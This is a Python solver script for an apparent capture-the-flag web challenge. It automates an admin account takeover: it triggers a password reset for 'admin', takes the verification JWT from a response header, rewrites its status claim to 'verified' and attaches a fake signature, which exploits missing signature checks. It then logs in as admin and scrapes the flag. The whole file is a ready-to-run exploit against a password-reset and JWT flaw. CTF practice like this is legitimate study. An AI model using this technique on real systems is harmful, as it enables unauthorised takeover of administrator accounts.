#!/usr/bin/env python3

import argparse
import base64
import http.cookiejar
import html
import json
import re
import ssl
import urllib.parse
import urllib.request


def build_opener(insecure=False):
    jar = http.cookiejar.CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(jar)]
    if insecure:
        context = ssl._create_unverified_context()
        handlers.append(urllib.request.HTTPSHandler(context=context))
    return urllib.request.build_opener(*handlers)


def request(opener, url, data=None):
    if data is not None:
        data = urllib.parse.urlencode(data).encode()
    with opener.open(url, data=data, timeout=15) as response:
        return response.read().decode("utf-8", errors="replace")


def request_response(opener, url, data=None):
    if data is not None:
        data = urllib.parse.urlencode(data).encode()
    return opener.open(url, data=data, timeout=15)


def b64url_decode(value):
    padding = "=" * (-len(value) % 4)
    return base64.urlsafe_b64decode(value + padding)


def b64url_encode(value):
    raw = value if isinstance(value, bytes) else value.encode("utf-8")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def main():
    parser = argparse.ArgumentParser(
        description="Solve trust Issues"
    )
    parser.add_argument(
        "url",
        help="Challenge base URL, for example https://password-is-not-the-problem.example/",
    )
    parser.add_argument(
        "--new-admin-password",
        default="AdminSolved2026!",
        help="Password to assign to the admin account",
    )
    parser.add_argument(
        "--insecure",
        action="store_true",
        help="Disable TLS certificate verification",
    )
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    opener = build_opener(args.insecure)

    forgot_response = request_response(
        opener,
        f"{base_url}/forgot-password",
        {"username": "admin"},
    )
    forgot_response.read()
    if not forgot_response.geturl().rstrip("/").endswith("/reset-password"):
        raise RuntimeError("Forgot-password flow did not redirect to reset-password")

    request(
        opener,
        f"{base_url}/reset-password",
        {
            "username": "admin",
            "new_password": args.new_admin_password,
            "confirm_password": args.new_admin_password,
        },
    )

    verification_response = request_response(opener, f"{base_url}/verification")
    verification_response.read()
    pending_token = verification_response.headers.get("X-Verification-JWT")
    if not pending_token:
        raise RuntimeError("Could not retrieve the pending verification JWT")

    parts = pending_token.split(".")
    if len(parts) != 3:
        raise RuntimeError("The verification JWT has an unexpected format")
    claims = json.loads(b64url_decode(parts[1]))
    claims["status"] = "verified"
    encoded_payload = b64url_encode(
        json.dumps(claims, separators=(",", ":"))
    )
    forged_token = f"{parts[0]}.{encoded_payload}.{b64url_encode(b'invalid-signature')}"

    verified_url = (
        f"{base_url}/verification?"
        + urllib.parse.urlencode({"token": forged_token})
    )
    confirm_page = request(opener, verified_url)
    if "Password changed successfully" not in confirm_page:
        raise RuntimeError("Password reset did not succeed")

    request(
        opener,
        f"{base_url}/login",
        {"username": "admin", "password": args.new_admin_password},
    )
    dashboard = request(opener, f"{base_url}/admin/dashboard")
    flag_match = re.search(r"[A-Za-z0-9_]+\{[^<}]+\}", html.unescape(dashboard))
    if not flag_match:
        raise RuntimeError("Admin dashboard did not contain a flag")

    print(f"[+] Flag: {flag_match.group(0)}")


if __name__ == "__main__":
    main()
